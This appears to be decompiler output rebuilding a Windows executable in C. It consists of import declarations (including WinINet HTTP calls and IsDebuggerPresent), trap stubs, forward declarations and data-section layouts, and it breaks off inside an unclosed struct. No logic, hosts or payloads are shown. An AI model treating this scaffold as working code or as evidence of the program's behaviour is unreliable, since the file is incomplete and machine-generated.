#define CloseHandle CloseHandle_of_headers
#define CreateFileA CreateFileA_of_headers
#define CreateFileW CreateFileW_of_headers
#define DecodePointer DecodePointer_of_headers
#define DeleteCriticalSection DeleteCriticalSection_of_headers
#define EncodePointer EncodePointer_of_headers
#define EnterCriticalSection EnterCriticalSection_of_headers
#define ExitProcess ExitProcess_of_headers
#define FlushFileBuffers FlushFileBuffers_of_headers
#define FreeEnvironmentStringsW FreeEnvironmentStringsW_of_headers
#define GetACP GetACP_of_headers
#define GetCPInfo GetCPInfo_of_headers
#define GetConsoleCP GetConsoleCP_of_headers
#define GetConsoleMode GetConsoleMode_of_headers
#define GetCurrentProcess GetCurrentProcess_of_headers
#define GetCurrentProcessId GetCurrentProcessId_of_headers
#define GetCurrentThreadId GetCurrentThreadId_of_headers
#define GetEnvironmentStringsW GetEnvironmentStringsW_of_headers
#define GetLastError GetLastError_of_headers
#define GetModuleFileNameA GetModuleFileNameA_of_headers
#define GetModuleFileNameW GetModuleFileNameW_of_headers
#define GetModuleHandleW GetModuleHandleW_of_headers
#define GetOEMCP GetOEMCP_of_headers
#define GetProcAddress GetProcAddress_of_headers
#define GetProcessHeap GetProcessHeap_of_headers
#define GetStdHandle GetStdHandle_of_headers
#define GetStringTypeW GetStringTypeW_of_headers
#define GetSystemTimeAsFileTime GetSystemTimeAsFileTime_of_headers
#define HeapAlloc HeapAlloc_of_headers
#define HeapFree HeapFree_of_headers
#define HeapReAlloc HeapReAlloc_of_headers
#define HeapSize HeapSize_of_headers
#define HttpOpenRequestA HttpOpenRequestA_of_headers
#define HttpSendRequestA HttpSendRequestA_of_headers
#define InitializeCriticalSectionAndSpinCount InitializeCriticalSectionAndSpinCount_of_headers
#define InternetCloseHandle InternetCloseHandle_of_headers
#define InternetConnectA InternetConnectA_of_headers
#define InternetOpenA InternetOpenA_of_headers
#define IsDebuggerPresent IsDebuggerPresent_of_headers
#define IsProcessorFeaturePresent IsProcessorFeaturePresent_of_headers
#define IsValidCodePage IsValidCodePage_of_headers
#define LCMapStringW LCMapStringW_of_headers
#define LeaveCriticalSection LeaveCriticalSection_of_headers
#define MultiByteToWideChar MultiByteToWideChar_of_headers
#define QueryPerformanceCounter QueryPerformanceCounter_of_headers
#define ReadFile ReadFile_of_headers
#define SetFilePointerEx SetFilePointerEx_of_headers
#define SetLastError SetLastError_of_headers
#define SetUnhandledExceptionFilter SetUnhandledExceptionFilter_of_headers
#define Sleep Sleep_of_headers
#define TerminateProcess TerminateProcess_of_headers
#define TlsAlloc TlsAlloc_of_headers
#define TlsFree TlsFree_of_headers
#define TlsGetValue TlsGetValue_of_headers
#define TlsSetValue TlsSetValue_of_headers
#define UnhandledExceptionFilter UnhandledExceptionFilter_of_headers
#define WideCharToMultiByte WideCharToMultiByte_of_headers
#define WriteConsoleW WriteConsoleW_of_headers
#define WriteFile WriteFile_of_headers
#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

#undef CloseHandle
#undef CreateFileA
#undef CreateFileW
#undef DecodePointer
#undef DeleteCriticalSection
#undef EncodePointer
#undef EnterCriticalSection
#undef ExitProcess
#undef FlushFileBuffers
#undef FreeEnvironmentStringsW
#undef GetACP
#undef GetCPInfo
#undef GetConsoleCP
#undef GetConsoleMode
#undef GetCurrentProcess
#undef GetCurrentProcessId
#undef GetCurrentThreadId
#undef GetEnvironmentStringsW
#undef GetLastError
#undef GetModuleFileNameA
#undef GetModuleFileNameW
#undef GetModuleHandleW
#undef GetOEMCP
#undef GetProcAddress
#undef GetProcessHeap
#undef GetStdHandle
#undef GetStringTypeW
#undef GetSystemTimeAsFileTime
#undef HeapAlloc
#undef HeapFree
#undef HeapReAlloc
#undef HeapSize
#undef HttpOpenRequestA
#undef HttpSendRequestA
#undef InitializeCriticalSectionAndSpinCount
#undef InternetCloseHandle
#undef InternetConnectA
#undef InternetOpenA
#undef IsDebuggerPresent
#undef IsProcessorFeaturePresent
#undef IsValidCodePage
#undef LCMapStringW
#undef LeaveCriticalSection
#undef MultiByteToWideChar
#undef QueryPerformanceCounter
#undef ReadFile
#undef SetFilePointerEx
#undef SetLastError
#undef SetUnhandledExceptionFilter
#undef Sleep
#undef TerminateProcess
#undef TlsAlloc
#undef TlsFree
#undef TlsGetValue
#undef TlsSetValue
#undef UnhandledExceptionFilter
#undef WideCharToMultiByte
#undef WriteConsoleW
#undef WriteFile
typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

static void UNRECOVERED_here(void) { for (;;) __debugbreak(); }
void *_alloca(size_t);
void *memcpy(void *, const void *, size_t);
void *memset(void *, int, size_t);
#ifndef CONCAT44
#define CONCAT44(high, low) ((uint64_t)((uint64_t)(high) << 32 | ((uint32_t)(low))))
#endif
#ifndef UNRECOVERED
#define UNRECOVERED() UNRECOVERED_here() // what the program does there is not known: it stops
#endif
#ifndef rep_movsd
#define rep_movsd(to, from, bytes) __movsd((unsigned long *)(to), (const unsigned long *)(from), (bytes) / 4)
#endif

// of other modules: what they take is not known, they are declared as what the calls read of them
__declspec(dllimport) int __stdcall CloseHandle(int);
__declspec(dllimport) int __stdcall CreateFileA(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall CreateFileW(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall DecodePointer(int);
__declspec(dllimport) int __stdcall DeleteCriticalSection(int);
__declspec(dllimport) int __stdcall EncodePointer(int);
__declspec(dllimport) int __stdcall EnterCriticalSection(int);
__declspec(dllimport) int __stdcall ExitProcess(int);
__declspec(dllimport) int __stdcall FlushFileBuffers(int);
__declspec(dllimport) int __stdcall FreeEnvironmentStringsW(int);
__declspec(dllimport) int __stdcall GetACP(void);
__declspec(dllimport) int __stdcall GetCPInfo(int, int);
__declspec(dllimport) int __stdcall GetConsoleCP(void);
__declspec(dllimport) int __stdcall GetConsoleMode(int, int);
__declspec(dllimport) int __stdcall GetCurrentProcess(void);
__declspec(dllimport) int __stdcall GetCurrentProcessId(void);
__declspec(dllimport) int __stdcall GetCurrentThreadId(void);
__declspec(dllimport) int __stdcall GetEnvironmentStringsW(void);
__declspec(dllimport) int __stdcall GetLastError(void);
__declspec(dllimport) int __stdcall GetModuleFileNameA(int, int, int);
__declspec(dllimport) int __stdcall GetModuleFileNameW(int, int, int);
__declspec(dllimport) int __stdcall GetModuleHandleW(int);
__declspec(dllimport) int __stdcall GetOEMCP(void);
__declspec(dllimport) int __stdcall GetProcAddress(int, int);
__declspec(dllimport) int __stdcall GetProcessHeap(void);
__declspec(dllimport) int __stdcall GetStdHandle(int);
__declspec(dllimport) int __stdcall GetStringTypeW(int, int, int, int);
__declspec(dllimport) int __stdcall GetSystemTimeAsFileTime(int);
__declspec(dllimport) int __stdcall HeapAlloc(int, int, int);
__declspec(dllimport) int __stdcall HeapFree(int, int, int);
__declspec(dllimport) int __stdcall HeapReAlloc(int, int, int, int);
__declspec(dllimport) int __stdcall HeapSize(int, int, int);
__declspec(dllimport) int __stdcall HttpOpenRequestA(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall HttpSendRequestA(int, int, int, int, int);
__declspec(dllimport) int __stdcall InitializeCriticalSectionAndSpinCount(int, int);
__declspec(dllimport) int __stdcall InternetCloseHandle(int);
__declspec(dllimport) int __stdcall InternetConnectA(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall InternetOpenA(int, int, int, int, int);
__declspec(dllimport) int __stdcall IsDebuggerPresent(void);
__declspec(dllimport) int __stdcall IsProcessorFeaturePresent(int);
__declspec(dllimport) int __stdcall IsValidCodePage(int);
__declspec(dllimport) int __stdcall LCMapStringW(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall LeaveCriticalSection(int);
__declspec(dllimport) int __stdcall MultiByteToWideChar(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall QueryPerformanceCounter(int);
__declspec(dllimport) int __stdcall ReadFile(int, int, int, int, int);
__declspec(dllimport) int __stdcall SetFilePointerEx(int, int, int, int, int);
__declspec(dllimport) int __stdcall SetLastError(int);
__declspec(dllimport) int __stdcall SetUnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall Sleep(int);
__declspec(dllimport) int __stdcall TerminateProcess(int, int);
__declspec(dllimport) int __stdcall TlsAlloc(void);
__declspec(dllimport) int __stdcall TlsFree(int);
__declspec(dllimport) int __stdcall TlsGetValue(int);
__declspec(dllimport) int __stdcall TlsSetValue(int, int);
__declspec(dllimport) int __stdcall UnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall WideCharToMultiByte(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteConsoleW(int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteFile(int, int, int, int, int);

// called, and not written here: they stop the program
uint64_t sub_401515() { for (;;) __debugbreak(); }
uint64_t sub_401642() { for (;;) __debugbreak(); }
uint64_t sub_401656() { for (;;) __debugbreak(); }
uint64_t sub_4018ea() { for (;;) __debugbreak(); }
uint64_t sub_401d57() { for (;;) __debugbreak(); }
uint64_t sub_402a30() { for (;;) __debugbreak(); }
uint64_t sub_402d6e() { for (;;) __debugbreak(); }
uint64_t sub_402e8b() { for (;;) __debugbreak(); }
uint64_t sub_402e97() { for (;;) __debugbreak(); }
uint64_t sub_402fc5() { for (;;) __debugbreak(); }
uint64_t sub_403072() { for (;;) __debugbreak(); }
uint64_t sub_403230() { for (;;) __debugbreak(); }
uint64_t sub_404241() { for (;;) __debugbreak(); }
uint64_t sub_40439f() { for (;;) __debugbreak(); }
uint64_t sub_4043d5() { for (;;) __debugbreak(); }
uint64_t sub_4049ef() { for (;;) __debugbreak(); }
uint64_t sub_404d97() { for (;;) __debugbreak(); }
uint64_t sub_404f12() { for (;;) __debugbreak(); }
uint64_t sub_405649() { for (;;) __debugbreak(); }
uint64_t sub_40565c() { for (;;) __debugbreak(); }
uint64_t sub_405812() { for (;;) __debugbreak(); }
uint64_t sub_405832() { for (;;) __debugbreak(); }
uint64_t sub_405836() { for (;;) __debugbreak(); }
uint64_t sub_4058c1() { for (;;) __debugbreak(); }
uint64_t sub_405b45() { for (;;) __debugbreak(); }
uint64_t sub_405e33() { for (;;) __debugbreak(); }
uint64_t sub_40632f() { for (;;) __debugbreak(); }
uint64_t sub_4063ff() { for (;;) __debugbreak(); }
uint64_t sub_4064e7() { for (;;) __debugbreak(); }
uint64_t sub_407803() { for (;;) __debugbreak(); }
uint64_t sub_4078ef() { for (;;) __debugbreak(); }
uint64_t sub_4082d1() { for (;;) __debugbreak(); }
uint64_t sub_40844b() { for (;;) __debugbreak(); }
uint64_t sub_4087e5() { for (;;) __debugbreak(); }
uint64_t sub_4089d4() { for (;;) __debugbreak(); }
uint64_t sub_409cdc() { for (;;) __debugbreak(); }
uint64_t sub_409cfd() { for (;;) __debugbreak(); }
uint64_t sub_40a5c8() { for (;;) __debugbreak(); }
uint64_t sub_40a5d9() { for (;;) __debugbreak(); }
uint64_t sub_40a659() { for (;;) __debugbreak(); }
uint64_t sub_40a671() { for (;;) __debugbreak(); }
uint64_t sub_40a6b3() { for (;;) __debugbreak(); }
uint64_t sub_40a6c4() { for (;;) __debugbreak(); }
uint64_t sub_40a738() { for (;;) __debugbreak(); }
uint64_t sub_40c0d9() { for (;;) __debugbreak(); }
uint64_t sub_40c4a1() { for (;;) __debugbreak(); }
uint64_t sub_40c4bd() { for (;;) __debugbreak(); }
uint64_t asm_mov() { for (;;) __debugbreak(); }
uint64_t asm_pushfd() { for (;;) __debugbreak(); }

int __cdecl sub_401100();
int __cdecl sub_401240();
void __cdecl sub_401418();
int __cdecl sub_40147c();
int __cdecl sub_401518();
int __cdecl sub_40181c();
int __cdecl sub_401870();
int __cdecl sub_401a0f();
int __cdecl sub_401b1c();
int __cdecl sub_401b61();
int __cdecl sub_401bcb();
void __cdecl sub_401bf8();
int __cdecl sub_401c29();
int __fastcall sub_401ccf();
int __cdecl sub_4028d7(char a1, int a2, int a3);
void __cdecl sub_40291f();
int __cdecl sub_40294b();
void __cdecl sub_4029d0();
void __cdecl sub_402a15();
int __cdecl sub_402ea3();
int __cdecl sub_402ebb();
int __cdecl sub_402f2a();
int __cdecl sub_402fcb();
int __cdecl sub_402fd4();
int __cdecl sub_402fdf();
void __cdecl sub_4030a6();
int __cdecl sub_40318e();
int __cdecl sub_4031c6();
int __cdecl sub_4031fc();
int __cdecl sub_40321e();
int __cdecl sub_403227();
void __cdecl sub_40334a();
int __cdecl sub_40335f();
int __cdecl sub_403373();
int __cdecl sub_403633();
int __fastcall sub_40363c();
int __cdecl sub_4036ef();
int __cdecl sub_40386b();
int __cdecl sub_403b66();
int __cdecl sub_403bb3();
void __cdecl sub_403c4f();
int __cdecl sub_403c8f();
int __cdecl sub_403d24();
int __cdecl sub_403d61();
int __cdecl sub_403d80();
int __cdecl sub_403da2();
int __cdecl sub_40409b();
int __cdecl sub_404108();
__int64 __cdecl sub_404120(unsigned int a1, unsigned __int8 a2, unsigned int a3);
int __cdecl sub_40424d();
int __cdecl sub_404293();
int __cdecl sub_4042f7();
int __cdecl sub_404300();
int __cdecl sub_4043a8();
int __cdecl sub_4043db();
int __cdecl sub_4043e4();
int __cdecl sub_40446c();
int __cdecl sub_40450c();
int __cdecl sub_404515();
int __cdecl sub_40454e();
void __cdecl sub_404563();
int __cdecl sub_40459b();
int __cdecl sub_4045e3();
int __cdecl sub_404674();
int __cdecl sub_404698();
int __cdecl sub_4046ec();
int __cdecl sub_404a46();
int __cdecl sub_404a9e();
int __cdecl sub_404b6b();
int __cdecl sub_404cfd();
int __cdecl sub_404d9a();
int __cdecl sub_404da3();
int __cdecl sub_404f15();
int __cdecl sub_404f4b();
int __cdecl sub_405136(unsigned __int8 a1, int a2);
int __cdecl sub_405190();
int __cdecl sub_40521b();
int __cdecl sub_405545();
__int64 __cdecl sub_405570();
int __cdecl sub_4055c0();
int __cdecl sub_405680();
int __cdecl sub_405846();
int __cdecl sub_405886();
int __cdecl sub_4058c4();
int __cdecl sub_4058ca();
int __cdecl sub_405982();
int __cdecl sub_405997();
int __cdecl sub_4059b1();
int __cdecl sub_405bc2();
int __cdecl sub_405bcf(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4);
int __cdecl sub_405c29();
int __cdecl sub_405c3f();
int __cdecl sub_406426();
int __cdecl sub_4064ed();
int __cdecl sub_406515();
int __cdecl sub_406d7a();
int __cdecl sub_40739a();
int __cdecl sub_40759e();
void __cdecl sub_4075e4();
int __cdecl sub_407602();
int __cdecl sub_4076fa();
int __cdecl sub_4078a9();
int __cdecl sub_407a7a();
int __cdecl sub_407b23();
int __cdecl sub_4083c9();
int __cdecl sub_408544();
void __cdecl sub_4086c0();
int __cdecl sub_4087f0();
int __cdecl sub_4089eb();
int __cdecl sub_40a77a();
int __cdecl sub_40b5ff();
int __fastcall sub_401000();
void __fastcall sub_401250();
int __cdecl sub_4012a0();
int __cdecl sub_401427();
int __cdecl sub_401467();
void __cdecl sub_40167f();
int __cdecl sub_4016b0();
int __cdecl sub_4017e8();
int __cdecl sub_4017fb();
int __cdecl sub_40182f();
int __cdecl sub_401a1c();
int __cdecl sub_401a47();
int __cdecl sub_401a57();
void __cdecl sub_403055();
void __cdecl sub_4030bc();
int __cdecl sub_4030e7();
int __cdecl sub_40317a();
int __cdecl sub_40394c();
int __cdecl sub_403985();
int __cdecl sub_4039a9();
int __cdecl sub_403b73();
void __cdecl sub_403d1c();
int __cdecl sub_403d42();
int __fastcall sub_403dd0();
int __cdecl sub_4040a9();
int __cdecl sub_4040b7();
int __cdecl sub_4040cc();
int __cdecl sub_4040e2();
int __cdecl sub_40462a();
void __cdecl sub_404781();
int __cdecl sub_4048db();
int __cdecl sub_40497b();
int __cdecl sub_4049f2();
int __cdecl sub_4049fb();
int __cdecl sub_404a64();
__int64 __cdecl sub_404b0c();
int __cdecl sub_405170();
int __cdecl sub_40536a();
int __cdecl sub_40548e();
__int64 __stdcall sub_4054b0();
__int64 __cdecl sub_4056c0();
int __cdecl sub_405c94();
int __cdecl sub_405d00();
int __cdecl sub_405d5c();
int __cdecl sub_405d75();
int __cdecl sub_40633d();
int __cdecl sub_406405();
int __cdecl sub_406e0c();
void __cdecl sub_406eb7();
void __cdecl sub_406fb3();
void __cdecl sub_40701a();
__int64 __cdecl sub_40773a();
int __cdecl sub_40780c();
__int64 __cdecl sub_407836();
void __cdecl sub_407a15();
__int64 __cdecl sub_407a34();
int __cdecl sub_407aab();
int __cdecl sub_407af9();
int __cdecl sub_407b6f();
int __cdecl sub_40844e();
int __cdecl sub_4084dd();
int __cdecl sub_40856a();
int __cdecl sub_40865f();
int __cdecl sub_408677();
int __cdecl sub_408833();
__int64 __cdecl sub_40c030();
__int64 __cdecl sub_40c3db();
int __cdecl sub_40c472();

// variables of the program, as they are when it starts: their name says where they are
#pragma pack(push, 1)
struct data_40d158 { // next to each other, as in the program
  void *off_40d158[2]; // its end is not proven
  unsigned __int8 unnamed_40d160[8];
  unsigned __int8 byte_40d168[112];
  unsigned __int8 byte_40d1d8[200]; // its end is not proven
  int dword_40d2a0[45];
  void *unnamed_40d354[1];
  unsigned __int8 byte_40d358[96];
  unsigned __int8 byte_40d3b8[88]; // its end is not proven
  unsigned __int8 byte_40d410[88];
  unsigned __int8 byte_40d468[72]; // its end is not proven
  unsigned __int8 byte_40d4b0[88];
  unsigned __int8 byte_40d508[96];
  unsigned __int8 byte_40d568[72]; // its end is not proven
  unsigned __int8 byte_40d5b0[88];
  unsigned __int8 byte_40d608[112];
  unsigned __int8 byte_40d678[80];
  unsigned __int8 byte_40d6c8[112];
  unsigned __int8 byte_40d738[112];
  unsigned __int8 byte_40d7a8[76];
  unsigned __int8 byte_40d7f4[68];
  unsigned __int8 byte_40d838[200]; // its end is not proven
  unsigned __int8 byte_40d900[104];
  unsigned __int8 byte_40d968[496];
  unsigned __int8 byte_40db58[104]; // its end is not proven
  unsigned __int8 byte_40dbc0[32]; // its end is not proven
  unsigned __int8 byte_40dbe0[28];
  unsigned __int8 byte_40dbfc[28];
  unsigned __int8 byte_40dc18[8]; // its end is not proven
  unsigned __int8 byte_40dc20[32]; // its end is not proven
  unsigned __int8 byte_40dc40[52];
  unsigned __int8 byte_40dc74[48];
  unsigned __int8 byte_40dca4[8];
  unsigned __int8 byte_40dcac[88];
  unsigned __int8 byte_40dd04[832];
  void *more_40e044[4];
  unsigned __int8 byte_40e054[12]; // its end is not proven
  unsigned __int8 byte_40e060[12];
  unsigned __int8 byte_40e06c[12];
  unsigned __int8 byte_40e078[24]; // its end is not proven
};
extern struct data_40d158 data_40d158;
#define off_40d158 data_40d158.off_40d158
#define byte_40d168 data_40d158.byte_40d168
#define byte_40d1d8 data_40d158.byte_40d1d8
#define dword_40d2a0 data_40d158.dword_40d2a0
#define byte_40d358 data_40d158.byte_40d358
#define byte_40d3b8 data_40d158.byte_40d3b8
#define byte_40d410 data_40d158.byte_40d410
#define byte_40d468 data_40d158.byte_40d468
#define byte_40d4b0 data_40d158.byte_40d4b0
#define byte_40d508 data_40d158.byte_40d508
#define byte_40d568 data_40d158.byte_40d568
#define byte_40d5b0 data_40d158.byte_40d5b0
#define byte_40d608 data_40d158.byte_40d608
#define byte_40d678 data_40d158.byte_40d678
#define byte_40d6c8 data_40d158.byte_40d6c8
#define byte_40d738 data_40d158.byte_40d738
#define byte_40d7a8 data_40d158.byte_40d7a8
#define byte_40d7f4 data_40d158.byte_40d7f4
#define byte_40d838 data_40d158.byte_40d838
#define byte_40d900 data_40d158.byte_40d900
#define byte_40d968 data_40d158.byte_40d968
#define byte_40db58 data_40d158.byte_40db58
#define byte_40dbc0 data_40d158.byte_40dbc0
#define byte_40dbe0 data_40d158.byte_40dbe0
#define byte_40dbfc data_40d158.byte_40dbfc
#define byte_40dc18 data_40d158.byte_40dc18
#define byte_40dc20 data_40d158.byte_40dc20
#define byte_40dc40 data_40d158.byte_40dc40
#define byte_40dc74 data_40d158.byte_40dc74
#define byte_40dca4 data_40d158.byte_40dca4
#define byte_40dcac data_40d158.byte_40dcac
#define byte_40dd04 data_40d158.byte_40dd04
#define byte_40e054 data_40d158.byte_40e054
#define byte_40e060 data_40d158.byte_40e060
#define byte_40e06c data_40d158.byte_40e06c
#define byte_40e078 data_40d158.byte_40e078
#define unk_40d2a4 (*(void * (*)[45])((char *)&data_40d158 + 332))
struct data_40e1b0 { // next to each other, as in the program
  unsigned __int8 byte_40e1b0[8];
  unsigned __int8 byte_40e1b8[8]; // its end is not proven
  unsigned __int8 byte_40e1c0[8];
  unsigned __int8 byte_40e1c8[8]; // its end is not proven
  unsigned __int8 byte_40e1d0[8];
  unsigned __int8 byte_40e1d8[8]; // its end is not proven
  unsigned __int8 byte_40e1e0[8];
  unsigned __int8 byte_40e1e8[16];
  unsigned __int8 byte_40e1f8[16];
  unsigned __int8 byte_40e208[16];
  unsigned __int8 byte_40e218[20];
  unsigned __int8 byte_40e22c[20]; // its end is not proven
  unsigned __int8 byte_40e240[16]; // its end is not proven
  unsigned __int8 byte_40e250[20];
  unsigned __int8 byte_40e264[8];
  unsigned __int8 byte_40e26c[8];
  unsigned __int8 byte_40e274[8];
  unsigned __int8 byte_40e27c[8];
  unsigned __int8 byte_40e284[8];
  unsigned __int8 byte_40e28c[8];
  unsigned __int8 byte_40e294[8];
  unsigned __int8 byte_40e29c[8];
  unsigned __int8 byte_40e2a4[8];
  unsigned __int8 byte_40e2ac[8];
  unsigned __int8 byte_40e2b4[8];
  unsigned __int8 byte_40e2bc[8];
  unsigned __int8 byte_40e2c4[16];
  unsigned __int8 byte_40e2d4[20];
  unsigned __int8 byte_40e2e8[12];
  unsigned __int8 byte_40e2f4[12]; // its end is not proven
  unsigned __int8 byte_40e300[12];
  unsigned __int8 byte_40e30c[12];
  unsigned __int8 byte_40e318[16];
  unsigned __int8 byte_40e328[20];
  unsigned __int8 byte_40e33c[16];
  unsigned __int8 byte_40e34c[20]; // its end is not proven
  unsigned __int8 byte_40e360[20];
  unsigned __int8 byte_40e374[8];
  unsigned __int8 byte_40e37c[8];
  unsigned __int8 byte_40e384[20];
  unsigned __int8 byte_40e398[40]; // its end is not proven
  unsigned __int8 byte_40e3c0[20];
  unsigned __int8 byte_40e3d4[396]; // its end is not proven
  unsigned __int8 byte_40e560[514];
  unsigned __int8 byte_40e762[2];
  unsigned __int8 byte_40e764[1284];
  int dword_40ec68[456];
  void *off_40f388[1]; // its end is not proven
  int dword_40f38c[455];
  unsigned __int8 byte_40faa8[8]; // its end is not proven
  unsigned __int8 byte_40fab0[8];
  unsigned __int8 byte_40fab8[8]; // its end is not proven
  unsigned __int8 byte_40fac0[16]; // its end is not proven
  unsigned __int8 byte_40fad0[8];
  unsigned __int8 byte_40fad8[8]; // its end is not proven
  unsigned __int8 byte_40fae0[8];
  unsigned __int8 byte_40fae8[8]; // its end is not proven
  unsigned __int8 byte_40faf0[8];
  unsigned __int8 byte_40faf8[8]; // its end is not proven
  unsigned __int8 byte_40fb00[8];
  unsigned __int8 byte_40fb08[8]; // its end is not proven
  unsigned __int8 byte_40fb10[8];
  unsigned __int8 byte_40fb18[8]; // its end is not proven
  unsigned __int8 byte_40fb20[8];
  unsigned __int8 byte_40fb28[8]; // its end is not proven
  unsigned __int8 byte_40fb30[8];
  unsigned __int8 byte_40fb38[8]; // its end is not proven
  unsigned __int8 byte_40fb40[8];
  unsigned __int8 byte_40fb48[8]; // its end is not proven
  unsigned __int8 byte_40fb50[8];
  unsigned __int8 byte_40fb58[8]; // its end is not proven
  unsigned __int8 byte_40fb60[8];
  unsigned __int8 byte_40fb68[8]; // its end is not proven
  unsigned __int8 byte_40fb70[8];
  unsigned __int8 byte_40fb78[8]; // its end is not proven
  unsigned __int8 byte_40fb80[8];
  unsigned __int8 byte_40fb88[8]; // its end is not proven
  unsigned __int8 byte_40fb90[8];
  unsigned __int8 byte_40fb98[8]; // its end is not proven
  unsigned __int8 byte_40fba0[8];
  unsigned __int8 byte_40fba8[8]; // its end is not proven
  unsigned __int8 byte_40fbb0[8];
  unsigned __int8 byte_40fbb8[8]; // its end is not proven
  unsigned __int8 byte_40fbc0[8];
  unsigned __int8 byte_40fbc8[8]; // its end is not proven
  unsigned __int8 byte_40fbd0[8];
  unsigned __int8 byte_40fbd8[8]; // its end is not proven
  unsigned __int8 byte_40fbe0[8];
  unsigned __int8 byte_40fbe8[8]; // its end is not proven
  unsigned __int8 byte_40fbf0[8];
  unsigned __int8 byte_40fbf8[8]; // its end is not proven
  unsigned __int8 byte_40fc00[8];
  unsigned __int8 byte_40fc08[8]; // its end is not proven
  unsigned __int8 byte_40fc10[8];
  unsigned __int8 byte_40fc18[8]; // its end is not proven
  unsigned __int8 byte_40fc20[8];
  unsigned __int8 byte_40fc28[8]; // its end is not proven
  unsigned __int8 byte_40fc30[8];
  unsigned __int8 byte_40fc38[8]; // its end is not proven
  unsigned __int8 byte_40fc40[8];
  unsigned __int8 byte_40fc48[8]; // its end is not proven
  unsigned __int8 byte_40fc50[8];
  unsigned __int8 byte_40fc58[8]; // its end is not proven
  unsigned __int8 byte_40fc60[8];
  unsigned __int8 byte_40fc68[8]; // its end is not proven
  unsigned __int8 byte_40fc70[8];
  unsigned __int8 byte_40fc78[8]; // its end is not proven
  unsigned __int8 byte_40fc80[8];
  unsigned __int8 byte_40fc88[8]; // its end is not proven
  unsigned __int8 byte_40fc90[8];
  unsigned __int8 byte_40fc98[8]; // its end is not proven
  unsigned __int8 byte_40fca0[8];
  unsigned __int8 byte_40fca8[8]; // its end is not proven
  unsigned __int8 byte_40fcb0[8];
  unsigned __int8 byte_40fcb8[8]; // its end is not proven
  unsigned __int8 byte_40fcc0[4];
  unsigned __int8 byte_40fcc4[12]; // its end is not proven
  unsigned __int8 byte_40fcd0[12];
  unsigned __int8 byte_40fcdc[12];
  unsigned __int8 byte_40fce8[12];
  unsigned __int8 byte_40fcf4[12]; // its end is not proven
  unsigned __int8 byte_40fd00[12];
  unsigned __int8 byte_40fd0c[12];
  unsigned __int8 byte_40fd18[12];
  unsigned __int8 byte_40fd24[12]; // its end is not proven
  unsigned __int8 byte_40fd30[12];
  unsigned __int8 byte_40fd3c[12];
  unsigned __int8 byte_40fd48[12];
  unsigned __int8 byte_40fd54[12]; // its end is not proven
  unsigned __int8 byte_40fd60[12];
  unsigned __int8 byte_40fd6c[12];
  unsigned __int8 byte_40fd78[12];
  unsigned __int8 byte_40fd84[12]; // its end is not proven
  unsigned __int8 byte_40fd90[12];
  unsigned __int8 byte_40fd9c[12];
  unsigned __int8 byte_40fda8[12];
  unsigned __int8 byte_40fdb4[12]; // its end is not proven
  unsigned __int8 byte_40fdc0[12];
  unsigned __int8 byte_40fdcc[12];
  unsigned __int8 byte_40fdd8[12];
  unsigned __int8 byte_40fde4[12]; // its end is not proven
  unsigned __int8 byte_40fdf0[12];
  unsigned __int8 byte_40fdfc[12];
  unsigned __int8 byte_40fe08[12];
  unsigned __int8 byte_40fe14[12]; // its end is not proven
  unsigned __int8 byte_40fe20[12];
  unsigned __int8 byte_40fe2c[12];
  unsigned __int8 byte_40fe38[12];
  unsigned __int8 byte_40fe44[12]; // its end is not proven
  unsigned __int8 byte_40fe50[12];
  unsigned __int8 byte_40fe5c[12];
  unsigned __int8 byte_40fe68[12];
  unsigned __int8 byte_40fe74[24];
  unsigned __int8 byte_40fe8c[12];
  unsigned __int8 byte_40fe98[12];
  unsigned __int8 byte_40fea4[12]; // its end is not proven
  unsigned __int8 byte_40feb0[12];
  unsigned __int8 byte_40febc[12];
  unsigned __int8 byte_40fec8[12];
  unsigned __int8 byte_40fed4[12]; // its end is not proven
  unsigned __int8 byte_40fee0[12];
  unsigned __int8 byte_40feec[12];
  unsigned __int8 byte_40fef8[12];
  unsigned __int8 byte_40ff04[12]; // its end is not proven
  unsigned __int8 byte_40ff10[12];
  unsigned __int8 byte_40ff1c[12];
  unsigned __int8 byte_40ff28[12];
  unsigned __int8 byte_40ff34[12]; // its end is not proven
  unsigned __int8 byte_40ff40[24];
  unsigned __int8 byte_40ff58[12];
  unsigned __int8 byte_40ff64[12]; // its end is not proven
  unsigned __int8 byte_40ff70[12];
  unsigned __int8 byte_40ff7c[12];
  unsigned __int8 byte_40ff88[12];
  unsigned __int8 byte_40ff94[12]; // its end is not proven
  unsigned __int8 byte_40ffa0[12];
  unsigned __int8 byte_40ffac[12];
  unsigned __int8 byte_40ffb8[12];
  unsigned __int8 byte_40ffc4[12]; // its end is not proven
  unsigned __int8 byte_40ffd0[12];
  unsigned __int8 byte_40ffdc[12];
  unsigned __int8 byte_40ffe8[12];
  unsigned __int8 byte_40fff4[16];
  unsigned __int8 byte_410004[16];
  unsigned __int8 byte_410014[16];
  unsigned __int8 byte_410024[16];
  unsigned __int8 byte_410034[12]; // its end is not proven
  unsigned __int8 byte_410040[12];
  unsigned __int8 byte_41004c[12];
  unsigned __int8 byte_410058[12];
  unsigned __int8 byte_410064[12]; // its end is not proven
  unsigned __int8 byte_410070[12];
  unsigned __int8 byte_41007c[12];
  unsigned __int8 byte_410088[12];
  unsigned __int8 byte_410094[12]; // its end is not proven
  unsigned __int8 byte_4100a0[12];
  unsigned __int8 byte_4100ac[12];
  unsigned __int8 byte_4100b8[24]; // its end is not proven
  unsigned __int8 byte_4100d0[12];
  unsigned __int8 byte_4100dc[24];
  unsigned __int8 byte_4100f4[12]; // its end is not proven
  unsigned __int8 byte_410100[12];
  unsigned __int8 byte_41010c[24];
  unsigned __int8 byte_410124[16];
  unsigned __int8 byte_410134[12]; // its end is not proven
  unsigned __int8 byte_410140[12];
  unsigned __int8 byte_41014c[12];
